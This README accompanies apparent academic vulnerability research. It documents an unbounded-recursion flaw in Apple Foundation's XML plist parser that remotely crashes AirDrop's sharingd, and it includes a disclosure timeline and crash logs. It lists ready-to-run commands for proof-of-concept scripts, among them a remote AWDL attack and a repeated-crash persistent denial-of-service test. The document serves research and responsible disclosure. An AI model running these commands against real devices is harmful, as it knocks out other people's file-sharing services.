# V2 — AirDrop XML Plist Unbounded Recursion (SIGBUS Stack Overflow)


> **Paper**: *Protocol Prying: Systematic Vulnerability Research in the Apple AirDrop and Android Quick Share Proximity Transfer Protocols*  
> **Venue**: WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)  
> **Authors**: Arash Ale Ebrahim, Nils Ole Tippenhauer

---

**CVE**: Pending  
**CWE**: CWE-674 (Uncontrolled Recursion)  
**CVSS**: 6.5 (AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H)  
**Paper section**: §4.2

---

## Vulnerability Description

`Foundation.XMLPlistScanner.scanDict()` does not enforce a maximum recursion depth when parsing XML-format property lists. A 6.1 KB payload containing ~200 nested `<dict>` elements overflows `sharingd`'s 512 KB HTTP-handler thread stack with SIGBUS (`EXC_BAD_ACCESS`). The same crash occurs in any Swift process using `PropertyListDecoder` with XML input — the bug is in Foundation, not sharingd-specific code.

**Root cause**: `XMLPlistScanner.scanDict()` calls `scanValue()`, which calls `scanDict()` recursively with no depth counter. Each frame consumes ~2.5 KB of stack. At depth 200, the 512 KB thread stack is exhausted.

**Impact**:
- Remote crash of `sharingd` (denial of service). Affects both `/Discover` and `/Ask` endpoints.
- **Persistent DoS**: After 3 consecutive crashes, launchd imposes a `throttleTimeout` (~60 s) before restarting `sharingd`, extending the unavailability window significantly.
- Affects macOS 13 through macOS 26.3, and iOS 16–26.3, on both Intel x86_64 and Apple Silicon ARM64e.

---

## Files

| File | Description |
|------|-------------|
| `reproduce_crash_002.py` | Full PoC reproducer (supports `--local`, `--target`, `--depth`, `--mode`) |
| `impact_assessment.py` | Measures persistent DoS: repeated crashes, port recovery, launchd throttle |
| `persistent_dos_test.py` | Lightweight persistent DoS test |
| `gen_test_plist.py` | Generates test XML plist payloads at varying depths |
| `parse_all_ips.py` | Parses `.ips` crash logs to extract signal, depth, throttleTimeout, consecutiveCrashCount |
| `APPLE-DISCLOSURE-REPORT.md` | Full disclosure to Apple Product Security (ARM64e disassembly, CVSS, timeline) |
| `APPLE-V2-RESPONSE.md` | Response to Apple's V2 follow-up questions (crash log + impact evidence) |
| `CRASH-002-root-cause-analysis.md` | Detailed root cause analysis |
| `crash-logs/` | 8 crash logs (macOS 15.7.4 Intel + macOS 26.3 ARM64e, local + remote) |
| `swift-standalone/foundation_crash_decoder.swift` | Standalone Swift proof: crashes Foundation without sharingd |
| `swift-standalone/foundation_crash_test.swift` | Alternate standalone test |
| `swift-standalone/foundation_crash_limited_stack.swift` | Reproducer with explicit 512 KB thread stack |

---

## Reproduction

**Requirements**: Python 3.10+, `cryptography` library, a Mac target with AirDrop enabled.

### Option A: Network attack over AWDL (primary claim)
```bash
python3 reproduce_crash_002.py --target fe80::TARGET_ADDR%awdl0 --depth 200 --mode single
```

### Option B: Local test (crashes this machine)
```bash
python3 reproduce_crash_002.py --local --depth 200
```

### Option C: Standalone Foundation proof (no network needed)
```bash
swiftc swift-standalone/foundation_crash_decoder.swift -o foundation_crash
./foundation_crash
# Expected: EXC_BAD_ACCESS (SIGBUS), no sharingd involved
```

### Option D: Persistent DoS demonstration
```bash
python3 impact_assessment.py --target fe80::TARGET_ADDR%awdl0 --count 4
# Watch sharingd PID change 4 times; 4th restart is delayed ~60s by launchd
```

**Depth parameter**: `--depth 200` reliably crashes on all tested macOS versions. `--depth 500` was also tested (crash log included). Legitimate AirDrop traffic uses nesting depth ≤ 4.

---

## Crash Log Evidence

### Remote AWDL crash on macOS 26.3 ARM64e (primary)

`crash-logs/sharingd-2026-03-05-071904.ips`

Key fields:
```
Exception Type:  EXC_BAD_ACCESS (SIGBUS)
Exception Subtype: KERN_PROTECTION_FAILURE at 0xfffffe...
Triggered by Thread: 12

Thread 12 Crashed:
  0  Foundation    Foundation.XMLPlistScanner.scanDict() + ...
  1  Foundation    Foundation.XMLPlistScanner.scanValue() + ...
  2  Foundation    Foundation.XMLPlistScanner.scanDict() + ...
  ... (repeating ~200 frames)
```

### Consecutive crash series (launchd throttle evidence)

Four consecutive crash logs from macOS 26.3 showing incrementing `consecutiveCrashCount`:

| File | PID | consecutiveCrashCount | throttleTimeout |
|------|-----|----------------------|-----------------|
| `sharingd-2026-03-05-071904.ips` | 51778 | 0 | 10s |
| `sharingd-2026-03-05-072341.ips` | 67923 | 1 | 10s |
| `sharingd-2026-03-05-072344.ips` | 70723 | 2 | 10s |
| `sharingd-2026-03-05-072353.ips` | 70727 | 3 | 60s |

The 60-second throttleTimeout on the 4th crash extends service unavailability to ~60 seconds per attack burst.

### Cross-platform evidence

| File | Platform | CPU | PID |
|------|----------|-----|-----|
| `sharingd-crash002-macos15.7.4-remote-awdl.ips` | macOS 15.7.4 (24G517) | Intel x86_64 | 553 |
| `sharingd-crash002-macos26.3-remote-awdl.ips` | macOS 26.3 (25D125) | Apple Silicon ARM64e | 51778 |

Both logs show identical `XMLPlistScanner.scanDict` recursion stacks, confirming cross-version impact.

---

## Disclosure Timeline

- **2026-02-20**: Reported to Apple Product Security (initial report)  
- **2026-02-28**: Apple sent V2 follow-up questions (crash log + impact evidence)  
- **2026-03-05**: Responded with macOS 26.3 remote crash evidence (this session's crash logs)  
- **Status**: Patch in progress
